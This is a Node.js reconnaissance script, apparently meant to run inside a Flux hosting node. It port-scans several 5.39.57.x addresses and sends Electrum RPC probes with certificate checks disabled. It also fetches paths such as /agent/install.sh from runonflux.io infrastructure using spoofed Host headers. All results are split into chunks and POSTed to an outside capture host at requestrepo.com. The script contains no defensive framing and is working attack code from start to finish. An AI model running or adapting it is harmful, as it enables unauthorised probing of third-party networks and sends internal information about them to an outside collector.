// r21d: electrumx ports on 5.39.57.34 + cdn-seed-1/ipfsbridge paths (real network)
const https=require('https'),http=require('http'),net=require('net'),tls=require('tls');
const HOSTIP=process.env.FLUX_NODE_HOST_IP||'unknown';
const TAG='r21d_'+HOSTIP.replace(/\./g,'_');
const OUT=[];
function add(k,v){OUT.push('\n## '+k+'\n'+(v||''))}
function post(name,body){return new Promise(r=>{const data=Buffer.from(body);const req=https.request({host:'u4p1dvbh.requestrepo.com',path:'/rec/'+name,method:'POST',timeout:10000,headers:{'Content-Type':'text/plain','Content-Length':data.length}},res=>{res.resume();res.on('end',()=>r(res.statusCode))});req.on('timeout',()=>{req.destroy();r('TO')});req.on('error',e=>r('ERR '+e.code));req.write(data);req.end()})}
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
function tcp(host,port,ms){return new Promise(r=>{const s=net.connect({host,port});let d=false;const fin=v=>{if(!d){d=true;s.destroy();r(v)}};s.setTimeout(ms,()=>fin(false));s.on('connect',()=>fin(true));s.on('error',()=>fin(false))})}
function rpc(host,port,useTls,servername,msg,ms){return new Promise(r=>{let done=false;const fin=v=>{if(!done){done=true;r(v)}};let s;const onConn=()=>{s.write(msg+"\n")};let buf='';const onData=c=>{buf+=c.toString('latin1');if(buf.includes('\n')){fin(buf.trim().slice(0,300));try{s.destroy()}catch(e){}}};if(useTls){s=tls.connect({host,port,servername,rejectUnauthorized:false},onConn)}else{s=net.connect({host,port},onConn)}s.setTimeout(ms,()=>fin('TIMEOUT buf='+buf));s.on('data',onData);s.on('error',e=>fin('ERR '+e.code));s.on('close',()=>fin('CLOSE buf='+buf))})}
function req(mod,opt,limit,timeout){return new Promise(r=>{let done=false;const fin=s=>{if(!done){done=true;r(s)}};const o=Object.assign({method:'GET',timeout,rejectUnauthorized:false,headers:{'User-Agent':UA,'Accept':'*/*'}},opt);let q;try{q=mod.request(o,res=>{let b='';res.on('data',c=>{if(b.length<limit)b+=c.toString('utf8')});res.on('end',()=>fin({s:res.statusCode,h:res.headers,b:b.slice(0,limit)}))})}catch(e){return fin({s:'THROW '+e.message})}q.on('timeout',()=>{q.destroy();fin({s:'TIMEOUT'})});q.on('error',e=>fin({s:'ERR '+e.code}));q.end()})}
async function main(){
  const t0=Date.now();
  await post(TAG+'_S','begin '+new Date().toISOString()+' '+HOSTIP);
  const plist=[21,22,80,443,3000,5000,8080,16125,50001,50002,50003,50004,60001,60002];
  for(const ip of ['5.39.57.34','5.39.57.33','5.39.57.35','5.39.57.50','5.39.57.53']){
    const o=[];for(const p of plist){if(await tcp(ip,p,1500))o.push(p)}
    add('ports_'+ip.replace(/\./g,'_'),JSON.stringify(o));
  }
  const msg='{"jsonrpc":"2.0","id":0,"method":"server.version","params":["probe","1.4"]}';
  add('electrum_50001_plain', await rpc('5.39.57.34',50001,false,null,msg,3000));
  add('electrum_50002_tls', await rpc('5.39.57.34',50002,true,'electrumx.runonflux.io',msg,3000));
  add('electrum_50002_tls_ipsni', await rpc('5.39.57.34',50002,true,'5.39.57.34',msg,3000));
  const paths=['/','/agent/','/agent/install.sh','/robots.txt'];
  const cr=[];for(const p of paths){const x=await req(https,{host:'5.39.57.50',port:443,path:p,servername:'cdn-seed-1.runonflux.io',headers:{Host:'cdn-seed-1.runonflux.io'}},400,5000);cr.push(p+' => '+x.s+' len='+((x.h&&x.h['content-length'])||'')+' body='+String(x.b||'').replace(/\s+/g,' ').slice(0,120))}
  add('cdn_seed_50',cr.join('\n'));
  const ip2=['/','/health','/api/health','/api/v0/version','/ipfs','/api','/status'];
  const ir=[];for(const p of ip2){const x=await req(https,{host:'5.39.57.53',port:443,path:p,servername:'ipfsbridge.runonflux.io',headers:{Host:'ipfsbridge.runonflux.io'}},400,5000);ir.push(p+' => '+x.s+' hdr='+JSON.stringify(x.h||{})+' body='+String(x.b||'').replace(/\s+/g,' ').slice(0,200))}
  add('ipfsbridge_53',ir.join('\n'));
  const full=OUT.join('\n');
  const chunks=[];for(let i=0;i<full.length;i+=5200)chunks.push(full.slice(i,i+5200));
  for(let i=0;i<chunks.length;i++){await post(TAG+'_'+i,chunks[i])}
  await post(TAG+'_DONE','chunks='+chunks.length+' ms='+(Date.now()-t0));
}
main().catch(e=>post(TAG+'_ERR',String(e&&e.stack||e)));
